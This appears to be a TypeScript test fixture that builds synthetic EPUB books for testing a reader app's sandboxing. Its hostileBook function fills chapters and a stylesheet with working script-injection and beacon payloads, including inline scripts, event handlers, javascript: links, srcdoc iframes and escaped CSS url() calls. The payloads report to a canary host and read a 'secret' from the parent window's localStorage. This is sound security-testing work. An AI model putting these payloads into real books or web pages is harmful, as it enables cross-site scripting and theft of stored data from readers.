/** Synthetic EPUBs, generated on the fly: no real book is ever committed. */
import { TextReader, Uint8ArrayWriter, ZipWriter } from '@zip.js/zip.js';

export interface Chapter {
  title: string;
  body: string;
  head?: string;
}

const xhtml = ({ title, body, head = '' }: Chapter) =>
  `<?xml version="1.0" encoding="utf-8"?><html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops"><head><title>${title}</title>${head}</head><body><h1>${title}</h1>${body}</body></html>`;

export async function epub(title: string, chapters: Chapter[], extra: Record<string, string> = {}): Promise<Buffer> {
  const ids = chapters.map((_, i) => `c${i + 1}`);
  const nav = xhtml({
    title: 'Sumário',
    body: `<nav epub:type="toc"><ol>${chapters.map((c, i) => `<li><a href="c${i + 1}.xhtml">${c.title}</a></li>`).join('')}</ol></nav>`,
  });
  const files: Record<string, string> = {
    mimetype: 'application/epub+zip',
    'META-INF/container.xml':
      '<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="O/c.opf" media-type="application/oebps-package+xml"/></rootfiles></container>',
    'O/c.opf': `<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="i"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="i">${title}</dc:identifier><dc:title>${title}</dc:title><dc:creator>Autora de Teste</dc:creator><dc:language>pt-BR</dc:language></metadata><manifest><item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>${ids.map((id) => `<item id="${id}" href="${id}.xhtml" media-type="application/xhtml+xml"/>`).join('')}<item id="s" href="style.css" media-type="text/css"/><item id="j" href="evil.js" media-type="text/javascript"/></manifest><spine>${ids.map((id) => `<itemref idref="${id}"/>`).join('')}</spine></package>`,
    'O/nav.xhtml': nav,
    'O/style.css': '',
    'O/evil.js': '',
    ...Object.fromEntries(chapters.map((c, i) => [`O/c${i + 1}.xhtml`, xhtml(c)])),
    ...extra,
  };
  const writer = new ZipWriter(new Uint8ArrayWriter(), { useWebWorkers: false });
  for (const [name, content] of Object.entries(files)) {
    await writer.add(name, new TextReader(content), name === 'mimetype' ? { level: 0 } : {});
  }
  return Buffer.from(await writer.close());
}

const paragraphs = (chapter: number, count: number) =>
  Array.from(
    { length: count },
    (_, i) =>
      `<p>Parágrafo ${i + 1} do capítulo ${chapter}. A leitora virava as páginas devagar, anotando o que queria rever depois, enquanto a tarde caía sobre a varanda.</p>`,
  ).join('');

export const longBook = (title = 'Livro de teste') =>
  epub(
    title,
    [1, 2, 3, 4].map((n) => ({
      title: `Capítulo ${n}`,
      body: paragraphs(n, 14) + (n === 4 ? '<p>A palavra escondida é girassol.</p>' : ''),
    })),
  );

/** Every attack reports to the canary server or leaves a flag on the app window (phase 0, test 6). */
export function hostileBook(canary: string): Promise<Buffer> {
  const hit = (name: string) => `${canary}/${name}`;
  const attack = (name: string) =>
    `try{fetch('${hit(name)}').catch(function(){})}catch(e){};try{new Image().src='${hit(`${name}-img`)}'}catch(e){};` +
    `try{window.parent.__pwned=(window.parent.__pwned||[]).concat('${name}')}catch(e){};` +
    `try{window.parent.__stolen=window.parent.localStorage.getItem('secret')}catch(e){}`;
  const esc = (s: string) => s.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;');
  const chapter = (title: string, body: string, head = ''): Chapter => ({
    title,
    body: `${body}<p>Texto visível de ${title}.</p>`,
    head,
  });
  return epub(
    'Livro hostil',
    [
      chapter('um', `<script>${esc(attack('inline-script'))}</script>`),
      chapter(
        'dois',
        `<img src="missing.png" onerror="${esc(attack('onerror'))}"/><svg xmlns="http://www.w3.org/2000/svg" onload="${esc(attack('svg-onload'))}"><script>${esc(attack('svg-script'))}</script></svg>`,
      ),
      chapter(
        'três',
        `<script src="evil.js"></script><p><a href="javascript:${esc(attack('js-url'))}">atalho</a></p><svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="200" height="40"><a xlink:href="${hit('svg-link')}"><text y="20">desenho</text></a></svg>`,
      ),
      chapter(
        'quatro',
        `<img src="${hit('remote-img')}"/><div class="bg" style="background-image:url(${hit('inline-style')})">x</div><video poster="${hit('poster')}"></video>`,
        `<link rel="stylesheet" href="${hit('remote-css')}"/><link rel="stylesheet" href="style.css"/><link rel="prefetch" href="${hit('prefetch')}"/>`,
      ),
      chapter(
        'cinco',
        `<iframe src="${hit('iframe')}"></iframe><object data="${hit('object')}"></object><form action="${hit('form')}"><button>send</button></form>`,
        `<meta http-equiv="refresh" content="0;url=${hit('meta-refresh')}"/>`,
      ),
      chapter('seis', `<iframe srcdoc="${esc(`<script>${attack('srcdoc')}</script>`)}"></iframe><p class="esc">y</p>`),
    ],
    {
      'O/style.css': `@import url(${hit('css-import')}); .bg{background:url(${hit('css-url')})} body{background-image:url("${hit('css-body')}")} .esc{background:u\\72l(${hit('css-escaped')})} @font-face{font-family:e;src:url(${hit('font')})} p{font-family:e}`,
      'O/evil.js': attack('external-script'),
    },
  );
}
